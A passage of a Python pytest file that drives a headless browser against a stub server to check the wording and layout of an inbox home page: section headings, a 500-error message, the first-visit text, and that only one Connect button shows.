                await browser.__aexit__(None, None, None)
            await stub.stop()
    return asyncio.run(go())


def test_done_since_is_not_drawn_empty_before_its_list_arrives():
    """"Nothing has finished since then." showed before the list arrived, then the list replaced it."""
    async def test(stub, page):
        await stub.polled(2)  # well past the first draw's wait for the lists
        before = await page.eval(SECTIONS)
        stub.release.set()
        rows = await until(page, "document.querySelectorAll('#inbox li.done').length")
        return before, rows, await page.eval(SECTIONS)
    before, rows, after = _late(test)
    assert before == ["Needs you", "Working"], before
    assert rows == 1 and after == ["Needs you", "Working", inbox.COPY["done_recent"]], after


def test_done_since_that_could_not_be_read_says_so_and_never_nothing_finished():
    async def test(stub, page):
        return await until(page, "(s => s && s.innerText)([...document.querySelectorAll('#inbox section')].find(s => "
                                 "s.querySelector('h3').textContent.startsWith('Done')))")
    text = _late(test, fail=500)
    assert "What finished could not be read: the Mac said 500." in text and "Nothing has finished" not in text, text


SEEN_BUTTONS = """[document.getElementById('connectbtn'), document.getElementById('topconnect')].filter(b => !b.hidden
  && !b.classList.contains('vacant') && b.getClientRects().length && getComputedStyle(b).visibility !== 'hidden').map(b => b.textContent.trim())"""


@pytest.mark.parametrize("width", [390, 1440])
def test_a_first_visit_with_no_session_is_the_hero_the_way_to_join_and_one_connect(width):
    """With no session the home said "No sessions yet" three times, drew three empty sections ("Nothing needs you",
    "No session is working", "Nothing has finished"), and offered two Connect buttons; Codex was not named."""
    async def go():
        stub = await InboxMac().start()
        stub.status = fixture(sessions=0)
        try:
            async with Browser() as browser:
                page = await browser.open(stub.url)
                await page.cdp("Emulation.setDeviceMetricsOverride", {"width": width, "height": 844 if width < 500 else 900,
                                                                       "deviceScaleFactor": 1, "mobile": False})
                await until(page, "document.body.classList.contains('inboxhome') && !!document.querySelector('#inbox .ib-sum').textContent")
                await stub.polled(2)
                return {"sections": await page.eval(SECTIONS), "sum": await page.eval("document.querySelector('#inbox .ib-sum').textContent"),
                        "sub": await page.eval("document.getElementById('sub').textContent"), "buttons": await page.eval(SEEN_BUTTONS)}
        finally:
            await stub.stop()
    got = asyncio.run(go())
    assert got["sections"] == [], got
    assert got["sum"] == ("No sessions yet. Join one: /pointe:voice in Claude Code, or pointe join codex or pointe join opencode "
                          "in its folder."), got
    assert "No sessions yet" not in got["sub"], got  # said once, on the home
    assert got["buttons"] == ["Connect"], got
